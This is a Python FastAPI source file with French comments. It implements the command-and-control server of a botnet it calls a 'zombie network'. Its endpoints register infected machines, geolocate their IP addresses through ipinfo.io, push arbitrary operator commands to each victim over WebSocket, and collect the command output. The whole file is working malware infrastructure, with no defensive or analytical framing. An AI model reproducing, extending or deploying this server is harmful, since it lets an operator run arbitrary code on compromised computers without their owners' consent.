import asyncio
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException
from typing import Dict, Optional
from pydantic import BaseModel
import time
import json
import requests
import threading

app = FastAPI()

# Dictionnaire pour garder une trace des zombies connectés
zombies = {}
zombies_connections: Dict[str, WebSocket] = {}
lock = threading.Lock()  # Verrou pour éviter des accès concurrents au dictionnaire


class ZombieInfo(BaseModel):
    id: str
    ip: Optional[str] = "N/A"
    os: Optional[str] = "N/A"


@app.get("/")
async def root():
    return {"message": "Bienvenue dans le Réseau Zombie"}


@app.post("/check_in")
async def check_in(zombie_info: ZombieInfo):
    zombie_id = zombie_info.id
    ip = zombie_info.ip
    geolocation = {}

    # Géolocalisation
    if ip and ip != "N/A":
        try:
            response = requests.get(f"https://ipinfo.io/{ip}/json", timeout=5)
            if response.status_code == 200:
                geo_data = response.json()
                geolocation = {
                    "latitude": float(geo_data.get("loc", "0,0").split(",")[0]),
                    "longitude": float(geo_data.get("loc", "0,0").split(",")[1]),
                    "city": geo_data.get("city", "Unknown"),
                    "country": geo_data.get("country", "Unknown"),
                }
        except requests.exceptions.RequestException as e:
            geolocation = {"error": f"Erreur de géolocalisation : {e}"}

    # Enregistrement du zombie
    with lock:
        zombies[zombie_id] = {
            "ip": ip,
            "os": zombie_info.os,
            "geolocation": geolocation,
            "last_seen": time.time(),
            "commands": zombies[zombie_id]["commands"] if zombie_id in zombies else [],
        }
    return {"status": "vérifié", "zombie_id": zombie_id}


@app.post("/send_command/{zombie_id}")
async def send_command(zombie_id: str, command: str):
    if zombie_id not in zombies_connections:
        raise HTTPException(status_code=404, detail="Zombie non trouvé ou non connecté")
    
    websocket = zombies_connections[zombie_id]
    await websocket.send_text(command)
    return {"status": "commande envoyée", "zombie_id": zombie_id, "command": command}


@app.websocket("/ws/dashboard")
async def websocket_dashboard(websocket: WebSocket):
    await websocket.accept()
    print("Dashboard WebSocket connecté")
    try:
        while True:
            await websocket.send_text("ping")
            await asyncio.sleep(30)  # Ping toutes les 30 secondes
    except WebSocketDisconnect:
        print("Dashboard déconnecté")


@app.get("/zombies")
async def get_zombies():
    with lock:
        if not zombies:
            return {"message": "Aucun zombie connecté"}
        return {zombie_id: {
            "ip": info.get("ip", "N/A"),
            "os": info.get("os", "N/A"),
            "geolocation": info.get("geolocation", {}),
            "last_seen": info.get("last_seen", 0)
        } for zombie_id, info in zombies.items()}


@app.post("/command_output")
async def command_output(zombie_id: str, output: str):
    if zombie_id not in zombies:
        raise HTTPException(status_code=404, detail="Zombie non trouvé")
    
    with lock:
        zombies[zombie_id]["last_result"] = output
    return {"status": "output reçu", "zombie_id": zombie_id}


@app.websocket("/ws/{zombie_id}")
async def websocket_endpoint(websocket: WebSocket, zombie_id: str):
    await websocket.accept()
    zombies_connections[zombie_id] = websocket

    # Initialise les données du zombie s'il n'existe pas déjà
    with lock:
        if zombie_id not in zombies:
            zombies[zombie_id] = {
                "ip": "N/A",
                "os": "N/A",
                "geolocation": {},
                "last_seen": time.time(),
                "commands": [],
            }

    try:
        while True:
            data = await websocket.receive_text()
            with lock:
                if data.startswith("result:"):
                    zombies[zombie_id]["last_result"] = data[len("result:"):].strip()
                elif data.startswith("check_in:"):
                    _, json_data = data.split(":", 1)
                    zombie_info = json.loads(json_data)
                    zombies[zombie_id].update(zombie_info)
                else:
                    print(f"Message inconnu : {data}")
    except WebSocketDisconnect:
        print(f"Zombie {zombie_id} déconnecté")
        with lock:
            if zombie_id in zombies_connections:
                del zombies_connections[zombie_id]
